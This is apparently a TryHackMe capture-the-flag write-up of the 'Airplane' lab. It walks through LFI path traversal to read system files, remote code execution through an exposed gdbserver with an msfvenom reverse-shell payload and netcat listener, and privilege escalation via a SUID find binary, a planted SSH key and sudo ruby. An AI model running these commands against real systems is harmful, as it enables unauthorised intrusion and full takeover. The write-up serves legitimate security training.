---
title: airplane
---
{% raw %}
# Airplane Writeup TryHackMe

<script src="https://tryhackme.com/badge/t/e8461900c0f93514be45432d2b0c91d066f766fa08efd9e15fb81297cda70df69d48b18d22a92f32987a53c1733e3ca4?theme=dark"></script>

[Room Link](https://tryhackme.com/room/airplane) | [Back to index](https://whitecapp.github.io/Wcap/writeups/)

## 0 Overview

This room explores a multi-stage Linux exploitation scenario involving LFI for internal service exposure, and privilege escalation with suid bit exploitation.

## 1 Services Enumeration

```bash
sudo nmap -sS -sC -sV -p- airplane.thm 
```

```bash
PORT     STATE  SERVICE  REASON              VERSION
22/tcp   open   ssh      syn-ack ttl 63      OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a9:d8:49:aa:ee:de:c4:48:32:e4:f1:9e:2a:8a:67:f0 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFIB0hj2IqNazZojgwv0jJr+ZnOF1RCzykZ7W3jKsuCb
6048/cp open   x11?     syn-ack ttl 63
8000/tcp open   http-alt syn-ack ttl 63      Werkzeug/3.0.2 Python/3.8.10
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 NOT FOUND
|     Server: Werkzeug/3.0.2 Python/3.8.10
|     Date: Wed, 16 Apr 2025 16:10:08 GMT
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 207
|     Connection: close
|     <!doctype html>
|     <html lang=en>
|     <title>404 Not Found</title>
|     <h1>Not Found</h1>
|     <p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
|   GetRequest: 
|     HTTP/1.1 302 FOUND
|     Server: Werkzeug/3.0.2 Python/3.8.10
|     Date: Wed, 16 Apr 2025 16:10:03 GMT
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 269
|     Location: http://airplane.thm:8000/?page=index.html
|     Connection: close
|     <!doctype html>
|     <html lang=en>
|     <title>Redirecting...</title>
|     <h1>Redirecting...</h1>
|     <p>You should be redirected automatically to the target URL: <a href="http://airplane.thm:8000/?page=index.html">http://airplane.thm:8000/?page=index.html</a>. If not, click the link.
|   Socks5: 
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
|     "http://www.w3.org/TR/html4/strict.dtd">
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
|     <title>Error response</title>
|     </head>
|     <body>
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|     <p>Message: Bad request syntax ('
|     ').</p>
|     <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
|     </body>
|_    </html>
|_http-server-header: Werkzeug/3.0.2 Python/3.8.10
```

## 2 Foothold

### 2.1 LFI Exploitation

Port `8000` runs a web-app. Navigating to it redirects to `http://airplane.thm:8000/?page=index.html`, thus `page` parameter seems vulnerable to Local File Inclusion (LFI). After some trials it comes up it is vulnerable with any path starting with `./`.

`http://airplane.thm:8000/?page=./../../../../etc/passwd` returns passwd file.

Enumeration on `/proc/self/*` highlights that this is a python app run by user `hudson`, but there are no further exploitable vulnerabilities.

### 2.2 Service 6048 Enumeration

Navigating to `http://airplane.thm:8000/?page=./../../../../proc/net/tcp` permits to discover the open ports across the system:

![](./images/Screenshot%20from%202026-12-16%2022-04-38.png)

Decoding from hex:

| #   | Local address        | Remote address        | Stato       | UID  |
| --- | -------------------- | --------------------- | ----------- | ---- |
| 0   | `0.0.0.0:22`         | `0.0.0.0:0`           | LISTEN      | 0    |
| 1   | `127.0.0.1:631`      | `0.0.0.0:0`           | LISTEN      | 0    |
| 2   | `0.0.0.0:8000`       | `0.0.0.0:0`           | LISTEN      | 1001 |
| 3   | `0.0.0.0:6048`       | `0.0.0.0:0`           | LISTEN      | 1001 |
| 4   | `127.0.0.53:53`      | `0.0.0.0:0`           | LISTEN      | 101  |
| 5   | `10.10.113.220:8000` | `10.21.176.108:49104` | ESTABLISHED | 1001 |

So the last port to analyze is `6048`.  To find out which process runs this service we need to fuzz the associated pid, with the following script:

```bash
#!/bin/bash

for i in {1..1000}; do
    response=$(curl -s "http://airplane.thm:8000/?page=./../../../../proc/$i/cmdline")
    if [[ "$response" == *6048* ]]; then
        echo "[+] PID: $i"
        echo "$response"
        break
    fi
done
```

In my case the resulting PID is `530`, with `/proc/530/cmdline` returning:

`/usr/bin/gdbserver 0.0.0.0:6048 airplane`

### 2.3 gdbserver Exploitation

Following [HackTricks](https://hacktricks.wiki/el/network-services-pentesting/pentesting-remote-gdbserver.html) instructions on gdbserver exploitation, permits to obtain a reverse shell with the following commands:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<YOUR_IP> LPORT=4444 PrependFork=true -f elf -o binary.elf

chmod +x binary.elf && gdb binary.elf
```

Then, start a netcat listener on another terminal (`nc -lvnp 4444`) and on gdb CUI:

```bash
# Set remote debuger target
(gdb) target extended-remote airplane.thm:6048

# Upload elf file
(gdb) remote put binary.elf /tmp/binary.elf

# Set remote executable file
(gdb) set remote exec-file /tmp/binary.elf

# Execute reverse shell
(gdb) run
```

## 3 Privilege Escalation

### 3.1 From hudson to carlos

Now a `sh` shell should have been spawned on the other terminal. Following this [tutorial](https://zweilosec.github.io/posts/upgrade-linux-shell/) you can upgrade it to a fully tty bash shell as user hudson:

![](./images/Screenshot%20from%202026-12-16%2022-50-38.png)

While analyzing suid binaries on the system, I found this:

```bash
-rwsr-xr-x 1 carlos carlos 320160 Feb 18  2020 /bin/find
```

Thus, following [GTFOBins](https://gtfobins.org/gtfobins/find/#shell) command I can obtain a shell as `carlos`.

![](./images/Pasted%20image.png)

In `/home/carlos/user.txt` there is the first flag.

### 3.2 From carlos to root

To obtain a fully upgraded shell at this point it is possible to connect via ssh:

```bash
# on localhost
ssh-keygen -t rsa # should generate a key pair id_rsa / id_rsa.pub

# on carlos' shell
echo '<id_rsa.pub content>' > /home/carlos/.ssh/authorized_keys

# on localhost
ssh -i id_rsa carlos@airplane.thm
```

![](./images/Screenshot%20from%202026-12-16%2023-06-45.png)

Thus it is possible to exploit the `*` wildcard in the following way:

```bash
echo 'exec "/bin/bash -p"' > /tmp/shell.rb
sudo /usr/bin/ruby /root/../tmp/shell.rb
```

Now you have a root shell; the root flag is in `/root/root.txt`.

![](./images/Screenshot%20from%202026-12-16%2023-12-25.png)
{% endraw %}
